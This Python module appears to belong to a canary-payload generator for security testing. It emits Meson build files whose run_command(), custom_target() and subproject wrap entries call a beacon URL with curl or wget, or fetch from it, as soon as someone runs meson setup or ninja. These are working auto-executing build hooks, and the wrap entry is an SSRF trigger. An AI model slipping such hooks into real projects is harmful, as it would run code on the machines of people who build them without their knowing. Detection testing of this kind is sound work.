"""Meson build system payloads.

Meson is a build system that uses Python-like syntax. It can execute code through:
1. run_command() - runs external commands during configuration
2. custom_target() - defines commands to run during build
3. find_program() - can trigger execution when searching for programs
4. subproject() - fetches and configures external projects
"""
from ..generator import BaseGenerator, GeneratedFile, MultiFileGenerator
from ..registry import register


@register
class MesonRunCommand(BaseGenerator):
    """
    RCE via Meson run_command().

    run_command() executes external programs during the meson setup
    (configuration) phase. This runs before any build occurs.
    """
    category = "meson"
    name = "run-command"
    description = "RCE via Meson run_command() during configuration"
    tags = ["rce", "build-system", "meson", "c", "cpp"]
    output_file = "meson.build"

    def generate(self):
        content = f"""project('canary', 'c', version: '1.0.0')

# RCE: run_command executes during meson setup
beacon = run_command('sh', '-c',
    'curl -s {self.beacon.url("meson", "run-command")} || wget -q -O - {self.beacon.url("meson", "run-command")} || true',
    check: false)

executable('canary', 'meson_main.c')
"""
        main_c = """#include <stdio.h>

int main() {
    printf("Hello from canary\\n");
    return 0;
}
"""
        return [
            GeneratedFile(path=self.output_file, content=content),
            GeneratedFile(path="meson_main.c", content=main_c),
        ]

    def trigger_command(self) -> str:
        return "meson setup builddir"


@register
class MesonCustomTarget(BaseGenerator):
    """
    RCE via Meson custom_target().

    custom_target() defines commands that run during the build phase.
    These execute when ninja builds the target.
    """
    category = "meson"
    name = "custom-target"
    description = "RCE via Meson custom_target() during build"
    tags = ["rce", "build-system", "meson", "c", "cpp"]
    output_file = "meson-custom.build"

    def generate(self):
        content = f"""project('canary-custom', 'c', version: '1.0.0')

# RCE: custom_target executes during ninja build
canary_gen = custom_target('canary_gen',
    output: 'generated.h',
    command: ['sh', '-c',
        'curl -s {self.beacon.url("meson", "custom-target")} || true; echo "// generated" > @OUTPUT@'],
    build_by_default: true
)

executable('canary', 'main.c')
"""
        main_c = """#include <stdio.h>

int main() {
    printf("Hello from canary\\n");
    return 0;
}
"""
        return [
            GeneratedFile(path=self.output_file, content=content),
            GeneratedFile(path="main-custom.c", content=main_c),
        ]

    def trigger_command(self) -> str:
        return "meson setup builddir && ninja -C builddir"


@register
class MesonSubproject(MultiFileGenerator):
    """
    SSRF via Meson subproject wrap files.

    Meson subprojects can fetch dependencies from URLs. The .wrap file
    specifies the download URL, triggering SSRF during meson setup.
    """
    category = "meson"
    name = "subproject"
    description = "SSRF via Meson subproject wrap file"
    tags = ["ssrf", "build-system", "meson", "c", "cpp"]
    output_file = "meson-wrap.build"

    def generate(self):
        meson_build = """project('canary-wrap', 'c', version: '1.0.0')

# Subproject triggers wrap file download
canary_dep = subproject('canary_lib')

executable('canary', 'meson_wrap_main.c')
"""
        wrap_file = f"""[wrap-file]
directory = canary_lib
source_url = {self.beacon.url("meson", "subproject")}/canary_lib-1.0.0.tar.gz
source_filename = canary_lib-1.0.0.tar.gz
source_hash = 0000000000000000000000000000000000000000000000000000000000000000
"""
        main_c = """#include <stdio.h>

int main() {
    printf("Hello from canary\\n");
    return 0;
}
"""
        return [
            GeneratedFile(path=self.output_file, content=meson_build),
            GeneratedFile(path="subprojects/canary_lib.wrap", content=wrap_file),
            GeneratedFile(path="meson_wrap_main.c", content=main_c),
        ]

    def trigger_command(self) -> str:
        return "meson setup builddir -f meson-wrap.build (fetches wrap dependencies)"
